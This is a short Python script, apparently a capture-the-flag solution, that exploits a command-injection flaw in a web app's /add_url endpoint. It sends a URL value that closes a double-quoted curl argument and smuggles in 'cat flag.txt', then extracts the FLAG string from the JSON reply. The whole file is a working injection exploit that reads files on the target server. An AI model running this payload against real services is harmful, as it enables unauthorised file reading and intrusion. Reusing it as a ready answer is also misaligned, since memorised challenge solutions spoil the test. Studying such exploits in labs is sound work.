import json, re, sys, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# command injection in the url passed to curl inside double quotes; the output must contain '200' to be echoed back
payload = 'http://127.0.0.1:1"; echo 200 $(cat flag.txt); echo "'
data = urllib.parse.urlencode({"url": payload}).encode()
txt = json.loads(urllib.request.urlopen(base + "/add_url", data=data).read().decode())["message"]
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt)
sys.exit(0 if m else 1)
